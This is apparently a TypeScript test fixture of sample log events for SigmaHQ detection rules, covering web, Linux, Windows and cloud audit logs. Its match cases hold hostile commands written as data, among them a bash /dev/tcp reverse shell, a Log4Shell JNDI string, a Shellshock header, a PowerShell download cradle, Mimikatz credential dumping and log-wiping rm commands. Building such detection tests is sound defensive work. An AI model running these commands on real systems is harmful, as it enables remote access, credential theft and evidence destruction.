/**
 * Sample logs for the SigmaHQ rules in rules/. Keys of an event are the field
 * names the rule uses (they go into the log metadata); `message` is the log
 * message. The test adds the service, product and category of the rule's
 * logsource.
 */
export type SampleEvent = Record<string, unknown>;

export interface RuleCase {
  match: SampleEvent[];
  noMatch: SampleEvent[];
}

const b64 = (text: string) => Buffer.from(text, 'utf8').toString('base64');
const msg = (message: string): SampleEvent => ({ message });

export const SIGMAHQ_CASES: Record<string, RuleCase> = {
  web_webshell_regeorg: {
    match: [{ 'cs-uri-query': '/tunnel.aspx?cmd=connect&target=10.0.0.5', 'cs-method': 'POST' }],
    noMatch: [
      { 'cs-uri-query': '/tunnel.aspx?cmd=read', 'cs-method': 'POST', 'cs-referer': 'https://example.org/' },
      { 'cs-uri-query': '/tunnel.aspx?cmd=read', 'cs-method': 'GET' },
      { 'cs-uri-query': '/index.html', 'cs-method': 'POST' },
    ],
  },
  web_path_traversal_exploitation_attempt: {
    match: [{ 'cs-uri-query': '/a?f=../../../etc/passwd' }, { 'cs-uri-query': '/a?f=..%252F..%252F..%252Fetc%252F' }],
    noMatch: [{ 'cs-uri-query': '/a?f=report.pdf' }, msg('GET /a?f=../../../etc/passwd')],
  },
  web_sql_injection_in_access_logs: {
    match: [
      { 'cs-method': 'GET', message: 'GET /p?id=1 UNION SELECT password FROM users' },
      { 'cs-method': 'GET', 'cs-uri-query': 'id=1%20or%201=1#', 'sc-status': 200 },
      { 'cs-method': 'GET', message: 'GET /p?q=select * from t', 'sc-status': 200 },
    ],
    noMatch: [
      { 'cs-method': 'GET', message: 'GET /p?id=1 UNION SELECT 1', 'sc-status': 404 },
      { 'cs-method': 'POST', message: 'POST /p UNION SELECT 1' },
      // the rule asks for a literal asterisk after "select "
      { 'cs-method': 'GET', message: 'GET /search+select name from t' },
      { 'cs-method': 'GET', message: 'GET /products?page=2' },
    ],
  },
  web_susp_useragents: {
    match: [{ 'cs-user-agent': 'sqlmap/1.7#stable' }, { 'cs-user-agent': 'Mozilla/5.00 (Nikto/2.1.6)' }],
    noMatch: [{ 'cs-user-agent': 'Mozilla/5.0 (Windows NT 10.0)' }, {}],
  },
  web_jndi_exploit: {
    match: [msg('GET ${jndi:ldap://203.0.113.9/Basic/ReverseShell/203.0.113.9/443}')],
    noMatch: [msg('GET /basic/index.html')],
  },
  web_source_code_enumeration: {
    match: [msg('GET /.git/config 200'), { 'cs-uri-query': '/.GIT/HEAD' }],
    noMatch: [msg('GET /legit/github.html')],
  },
  web_iis_tilt_shortname_scan: {
    match: [{ 'cs-uri-query': '/abc~1*/a.aspx', 'cs-method': 'OPTIONS', 'sc-status': 200 }],
    noMatch: [
      { 'cs-uri-query': '/abc~1*/a.aspx', 'cs-method': 'OPTIONS', 'sc-status': 404 },
      { 'cs-uri-query': '/abc/a.aspx', 'cs-method': 'GET', 'sc-status': 200 },
    ],
  },
  web_ssti_in_access_logs: {
    match: [{ 'cs-method': 'GET', message: 'GET /s?name={{7*7}} and ={{7*7}}' }],
    noMatch: [
      { 'cs-method': 'GET', message: 'GET /s?name={{7*7}} ={{7*7}}', 'sc-status': 404 },
      { 'cs-method': 'GET', message: 'GET /s?name=bob' },
    ],
  },
  web_apache_segfault: {
    match: [msg('[core:notice] child pid 3456 exit signal Segmentation fault (11)')],
    noMatch: [msg('[core:notice] caught SIGTERM, shutting down')],
  },
  web_nginx_core_dump: {
    match: [msg('worker process 12 exited on signal 6 (core dumped)')],
    noMatch: [msg('worker process 12 exited with code 0')],
  },
  proxy_ua_empty: {
    match: [{ 'c-useragent': '' }],
    noMatch: [{ 'c-useragent': 'curl/8.0' }, {}, { 'c-useragent': null }],
  },
  proxy_ua_bitsadmin_susp_tld: {
    match: [{ 'c-useragent': 'Microsoft BITS/7.8', 'cs-host': 'files.badhost.xyz' }],
    noMatch: [
      { 'c-useragent': 'Microsoft BITS/7.8', 'cs-host': 'download.windowsupdate.com' },
      { 'c-useragent': 'Mozilla/5.0', 'cs-host': 'files.badhost.xyz' },
    ],
  },
  web_susp_windows_path_uri: {
    match: [{ 'cs-uri-query': '/view?file=C:/Windows/win.ini' }],
    noMatch: [{ 'cs-uri-query': '/view?file=notes.txt' }],
  },

  lnx_buffer_overflows: {
    match: [msg('*** stack smashing detected ***: terminated')],
    noMatch: [msg('stack trace follows')],
  },
  lnx_clear_syslog: {
    match: [msg('sudo rm -rf /var/log/syslog')],
    noMatch: [msg('rm -f /var/log/syslog.1 && ls /syslog.'), msg('tail /var/log/syslog')],
  },
  lnx_shellshock: {
    match: [msg('User-Agent: () { :; }; /bin/cat /etc/passwd')],
    noMatch: [msg('function f() { return; }')],
  },
  lnx_susp_dev_tcp: {
    match: [msg('bash -i >& /dev/tcp/203.0.113.5/4444 0>&1')],
    noMatch: [msg('ls -l /dev/tcp')],
  },
  lnx_privileged_user_creation: {
    match: [msg('useradd[1337]: new user: name=john, UID=0, GID=0, home=/home/john')],
    noMatch: [msg('useradd[1337]: new user: name=john, UID=1001, GID=1001'), msg('session opened UID=0, GID=0,')],
  },
  lnx_clamav_relevant_message: {
    match: [msg('/srv/x.exe: Trojan.Agent-12 FOUND'), msg('Webshell.PHP FOUND')],
    noMatch: [msg('/srv/x.exe: OK'), msg('FOUND nothing of the Trojan kind')],
  },
  lnx_cron_crontab_file_modification: {
    match: [msg('crontab[223]: (root) REPLACE (root)')],
    noMatch: [msg('crontab[223]: (root) LIST (root)')],
  },
  lnx_auditd_audio_capture: {
    match: [
      { type: 'EXECVE', a0: 'arecord', a1: '-vv', a2: '-fdat' },
      { type: 'SYSCALL', exe: '/usr/bin/ecasound', SYSCALL: 'memfd_create' },
    ],
    noMatch: [{ type: 'EXECVE', a0: 'arecord', a1: '-l' }, { type: 'SYSCALL', exe: '/usr/bin/bash', SYSCALL: 'memfd_create' }],
  },
  proc_creation_lnx_base64_decode: {
    match: [{ Image: '/usr/bin/base64', CommandLine: 'base64 -d payload.txt' }],
    noMatch: [{ Image: '/usr/bin/base64', CommandLine: 'base64 payload.bin' }, { Image: '/usr/bin/cat', CommandLine: 'cat -d' }],
  },
  proc_creation_lnx_at_command: {
    match: [{ Image: '/usr/bin/at' }],
    noMatch: [{ Image: '/usr/bin/cat' }],
  },
  proc_creation_lnx_clear_logs: {
    match: [{ Image: '/bin/rm', CommandLine: 'rm -rf /var/log/auth.log' }],
    noMatch: [
      { Image: '/bin/rm', CommandLine: 'rm -f /var/log/sysstat/sa01' },
      { Image: '/bin/rm', CommandLine: 'rm /tmp/x' },
    ],
  },
  proc_creation_lnx_cap_setuid: {
    match: [{ Image: '/usr/sbin/setcap', CommandLine: 'setcap cap_setuid+ep /tmp/x' }],
    noMatch: [{ Image: '/usr/sbin/setcap', CommandLine: 'setcap cap_net_raw+ep /tmp/x' }],
  },
  net_connection_lnx_susp_malware_callback_port: {
    match: [
      { Initiated: 'true', DestinationPort: 4444, DestinationIp: '203.0.113.7' },
      { Initiated: 'true', DestinationPort: 4444, DestinationIp: '2001:db8::1' },
    ],
    noMatch: [
      { Initiated: 'true', DestinationPort: 4444, DestinationIp: '10.1.2.3' },
      { Initiated: 'true', DestinationPort: 4444, DestinationIp: 'fe80::1' },
      { Initiated: 'true', DestinationPort: 4444, DestinationIp: 'fd12:3456::1' },
      { Initiated: 'true', DestinationPort: 4444, DestinationIp: '::1' },
      { Initiated: 'true', DestinationPort: 443, DestinationIp: '203.0.113.7' },
    ],
  },

  proc_creation_win_bash_file_execution: {
    match: [
      { Image: 'C:\\Windows\\System32\\bash.exe', CommandLine: 'bash.exe script.sh' },
      { OriginalFileName: 'bash.exe', CommandLine: 'bash run.sh' },
    ],
    noMatch: [
      { Image: 'C:\\Windows\\System32\\bash.exe', CommandLine: 'bash.exe -c whoami' },
      { Image: 'C:\\Windows\\System32\\bash.exe' },
      { Image: 'C:\\Windows\\System32\\bash.exe', CommandLine: '' },
      { Image: 'C:\\Windows\\System32\\bash.exe', CommandLine: 'bash' },
      { Image: 'C:\\Windows\\System32\\cmd.exe', CommandLine: 'cmd script.sh' },
    ],
  },
  proc_creation_win_powershell_base64_frombase64string: {
    match: [
      { CommandLine: `powershell -enc ${b64('$x=[Convert]::FromBase64String($y)')}` },
      { CommandLine: 'powershell -e OgA6AEYAcgBvAG0AQgBhAHMAZQA2ADQAUwB0AHIAaQBuAGcA' },
    ],
    noMatch: [{ CommandLine: 'powershell -enc ' + b64('Get-ChildItem') }],
  },
  proc_creation_win_hktl_wsass: {
    match: [
      { Image: 'C:\\Temp\\wsass.exe' },
      { CommandLine: 'wsass.exe C:\\Windows\\System32\\WerFaultSecure.EXE 712' },
      { Hashes: 'MD5=ab,IMPHASH=32F5095C9BBDCACF28FD4060EB4DFC42' },
    ],
    noMatch: [{ Image: 'C:\\Windows\\System32\\lsass.exe', CommandLine: 'lsass.exe' }],
  },
  file_event_win_susp_double_extension: {
    match: [{ TargetFilename: 'C:\\Users\\a\\Downloads\\invoice.PDF.exe' }, { TargetFilename: 'C:\\x\\tool.zip.exe' }],
    noMatch: [
      { TargetFilename: 'C:\\x\\logo.png.svg' },
      { TargetFilename: '/usr/share/icons/a/b.png.bat' },
      { TargetFilename: 'C:\\x\\report.pdf' },
    ],
  },
  win_security_successful_external_remote_rdp_login: {
    match: [{ EventID: 4624, LogonType: 10, IpAddress: '203.0.113.20' }],
    noMatch: [
      { EventID: 4624, LogonType: 10, IpAddress: '192.168.1.5' },
      { EventID: 4624, LogonType: 10, IpAddress: '::ffff:192.168.1.5' },
      { EventID: 4624, LogonType: 10, IpAddress: '-' },
      { EventID: 4624, LogonType: 10, IpAddress: '' },
      { EventID: 4624, LogonType: 10 },
      { EventID: 4624, LogonType: 3, IpAddress: '203.0.113.20' },
    ],
  },
  win_security_susp_failed_logon_source: {
    match: [{ EventID: 4625, IpAddress: '203.0.113.20' }, { EventID: '4625', IpAddress: '2001:db8::5' }],
    noMatch: [
      { EventID: 4625, IpAddress: '10.0.0.4' },
      { EventID: 4625, IpAddress: '-' },
      { EventID: 4624, IpAddress: '203.0.113.20' },
    ],
  },
  win_system_cobaltstrike_service_installs: {
    match: [
      { Provider_Name: 'Service Control Manager', EventID: 7045, ImagePath: '\\\\127.0.0.1\\ADMIN$\\a1b2c3.exe' },
      { Provider_Name: 'Service Control Manager', EventID: 7045, ImagePath: '%COMSPEC% /b /c start /b /min powershell -nop' },
    ],
    noMatch: [
      { Provider_Name: 'Service Control Manager', EventID: 7045, ImagePath: 'C:\\Program Files\\App\\svc.exe' },
      { Provider_Name: 'Service Control Manager', EventID: 7036, ImagePath: '\\\\127.0.0.1\\ADMIN$\\a1b2c3.exe' },
    ],
  },
  proc_creation_win_powershell_base64_iex: {
    match: [{ CommandLine: `powershell -enc ${b64('a; IEX (New-Object Net.WebClient)')}` }],
    noMatch: [{ CommandLine: 'powershell -File deploy.ps1' }],
  },
  proc_creation_win_certoc_load_dll: {
    match: [
      { Image: 'C:\\Windows\\System32\\certoc.exe', CommandLine: 'certoc.exe -LoadDLL c:\\temp\\a.dll' },
      { OriginalFileName: 'CertOC.exe', CommandLine: 'x.exe /LoadDLL c:\\temp\\a.dll' },
      { OriginalFileName: 'CertOC.exe', CommandLine: 'x.exe \u2013LoadDLL c:\\temp\\a.dll' },
    ],
    noMatch: [{ Image: 'C:\\Windows\\System32\\certoc.exe', CommandLine: 'certoc.exe -GetCACAPS' }],
  },
  proc_creation_win_certreq_download: {
    match: [{ Image: 'C:\\Windows\\System32\\certreq.exe', CommandLine: 'certreq /post /config http://203.0.113.4/ a.txt' }],
    noMatch: [{ Image: 'C:\\Windows\\System32\\certreq.exe', CommandLine: 'certreq -new request.inf out.req' }],
  },
  win_exchange_set_oabvirtualdirectory_externalurl: {
    match: [msg("Set-OabVirtualDirectory -ExternalUrl 'http://x/<script language=\"JScript\">function Page_Load(){}</script>'")],
    noMatch: [msg("Set-OabVirtualDirectory -ExternalUrl 'https://mail.example.org/oab'")],
  },
  win_exchange_proxyshell_remove_mailbox_export: {
    match: [msg('Remove-MailboxExportRequest -Identity "a" -Confirm "False"')],
    noMatch: [msg('Remove-MailboxExportRequest -Identity "a"')],
  },
  posh_ps_malicious_keywords: {
    match: [{ ScriptBlockText: 'Invoke-mimikatz -DumpCreds' }],
    noMatch: [{ ScriptBlockText: 'Get-Process | Sort-Object CPU' }, msg('Mimikatz mentioned in a comment')],
  },

  aws_cloudtrail_bucket_deleted: {
    match: [{ eventName: 'DeleteBucket' }, { eventName: 'DeleteBucket', errorCode: 'Success' }, { eventName: 'DeleteBucket', errorCode: null }],
    noMatch: [{ eventName: 'DeleteBucket', errorCode: 'AccessDenied' }, { eventName: 'CreateBucket' }],
  },
  aws_cloudtrail_disable_logging: {
    match: [{ eventSource: 'cloudtrail.amazonaws.com', eventName: 'StopLogging' }],
    noMatch: [{ eventSource: 'cloudtrail.amazonaws.com', eventName: 'StartLogging' }],
  },
  aws_cloudtrail_console_login_success_without_mfa: {
    match: [{ eventName: 'ConsoleLogin', additionalEventData: { MFAUsed: 'No' }, responseElements: { ConsoleLogin: 'Success' } }],
    noMatch: [{ eventName: 'ConsoleLogin', additionalEventData: { MFAUsed: 'Yes' }, responseElements: { ConsoleLogin: 'Success' } }],
  },
  aws_cloudtrail_console_login_failed_authentication: {
    match: [{ eventName: 'ConsoleLogin', errorMessage: 'Failed authentication' }],
    noMatch: [{ eventName: 'ConsoleLogin' }],
  },
  aws_cloudtrail_guardduty_detector_deleted_or_updated: {
    match: [
      { eventSource: 'guardduty.amazonaws.com', eventName: 'DeleteDetector' },
      { eventSource: 'guardduty.amazonaws.com', eventName: 'UpdateDetector', requestParameters: { enable: false } },
    ],
    noMatch: [
      { eventSource: 'guardduty.amazonaws.com', eventName: 'UpdateDetector', requestParameters: { enable: true } },
      { eventSource: 'guardduty.amazonaws.com', eventName: 'DeleteDetector', errorCode: 'AccessDenied' },
    ],
  },
  aws_delete_saml_provider: {
    match: [{ eventSource: 'iam.amazonaws.com', eventName: 'DeleteSAMLProvider', status: 'success' }],
    noMatch: [{ eventSource: 'iam.amazonaws.com', eventName: 'CreateSAMLProvider', status: 'success' }],
  },
  aws_cloudtrail_new_acl_entries: {
    match: [{ eventSource: 'ec2.amazonaws.com', eventName: 'CreateNetworkAclEntry' }],
    noMatch: [{ eventSource: 'ec2.amazonaws.com', eventName: 'DescribeNetworkAcls' }],
  },
  azure_dns_zone_modified_or_deleted: {
    match: [{ operationName: 'MICROSOFT.NETWORK/DNSZONES/A/DELETE' }],
    noMatch: [{ operationName: 'MICROSOFT.NETWORK/DNSZONES/A/READ' }],
  },
  azure_firewall_modified_or_deleted: {
    match: [{ operationName: 'Microsoft.Network/azureFirewalls/write' }],
    noMatch: [{ operationName: 'MICROSOFT.NETWORK/AZUREFIREWALLS/READ' }],
  },
  gcp_bucket_enumeration: {
    match: [{ gcp: { audit: { method_name: 'storage.buckets.list' } } }],
    noMatch: [{ gcp: { audit: { method_name: 'storage.buckets.get' } } }],
  },
  gcp_dns_zone_modified_or_deleted: {
    match: [{ 'gcp.audit.method_name': 'dns.managedZones.delete' }],
    noMatch: [{ 'gcp.audit.method_name': 'dns.managedZones.get' }],
  },

  // Events whose fields hold lists and objects, as cloud audit logs do
  azure_ad_new_root_ca_added: {
    match: [{"OperationName":"Set Company Information","TargetResources":[{"modifiedProperties":[{"displayName":"x","newValue":"[TrustedCAsForPasswordlessAuth]"}]}]}],
    noMatch: [{}],
  },
  azure_user_account_mfa_disable: {
    match: [{"LoggedByService":"Core Directory","Category":"UserManagement","OperationName":"Update user","TargetResources":[{"ModifiedProperties":[{"DisplayName":"StrongAuthenticationRequirement","NewValue":"[{\"State\":0}]"}]}]}],
    noMatch: [{}],
  },
  azure_ad_certificate_based_authencation_enabled: {
    match: [{"OperationName":"Authentication Methods Policy Update","TargetResources":[{"modifiedProperties":[{"displayName":"AuthenticationMethodsPolicy"}]}]}],
    noMatch: [{}],
  },
  azure_ad_users_added_to_device_admin_roles: {
    match: [{"Category":"RoleManagement","OperationName":"Add member to role","TargetResources":[{"id":"7698a772-787b-4ac8-901f-60d6b08affd2"}]}],
    noMatch: [{}],
  },
  azure_app_role_added: {
    match: [{"targetResources":[{"type":"User"},{"type":"Service Principal"}],"properties":{"message":"Add member to role"}}],
    noMatch: [{}],
  },
  aws_ecs_task_definition_cred_endpoint_query: {
    match: [{"eventSource":"ecs.amazonaws.com","eventName":"RegisterTaskDefinition","requestParameters":{"containerDefinitions":[{"command":["sh","-c","curl $AWS_CONTAINER_CREDENTIALS_RELATIVE_URI"]}]}}],
    noMatch: [{}],
  },
  aws_disable_bucket_versioning: {
    match: [{"eventSource":"s3.amazonaws.com","eventName":"PutBucketVersioning","requestParameters":{"VersioningConfiguration":{"Status":"Suspended"}}}],
    noMatch: [{}],
  },
  aws_new_lambda_layer_attached: {
    match: [{"eventSource":"lambda.amazonaws.com","eventName":"UpdateFunctionConfiguration20150331v2","requestParameters":{"layers":["arn:1","arn:2"]}}],
    noMatch: [{}],
  },
  gcp_access_policy_deleted: {
    match: [{"data":{"protoPayload":{"serviceName":"accesscontextmanager.googleapis.com","authorizationInfo":[{"permission":"accesscontextmanager.accessPolicies.delete","granted":true}]}}}],
    noMatch: [{}],
  },
  kubernetes_audit_privileged_pod_creation: {
    match: [{"verb":"create","objectRef":{"resource":"pods"},"capabilities":["SYS_ADMIN","NET_ADMIN"]}],
    noMatch: [{}],
  },
  proc_creation_lnx_mal_shai_hulud_malicious_npm_package_installation: {
    match: [{ Image: '/usr/bin/node', CommandLine: 'npm install 02-echo@0.0.7' }],
    noMatch: [{ Image: '/usr/bin/node', CommandLine: 'npm install left-pad@1.3.0' }],
  },
  proc_creation_win_mal_shai_hulud_malicious_npm_package_installation: {
    match: [{ Image: 'C:\\Program Files\\nodejs\\node.exe', CommandLine: 'npm install 02-echo@0.0.7' }],
    noMatch: [{ Image: 'C:\\Program Files\\nodejs\\node.exe', CommandLine: 'npm install left-pad@1.3.0' }],
  },
};
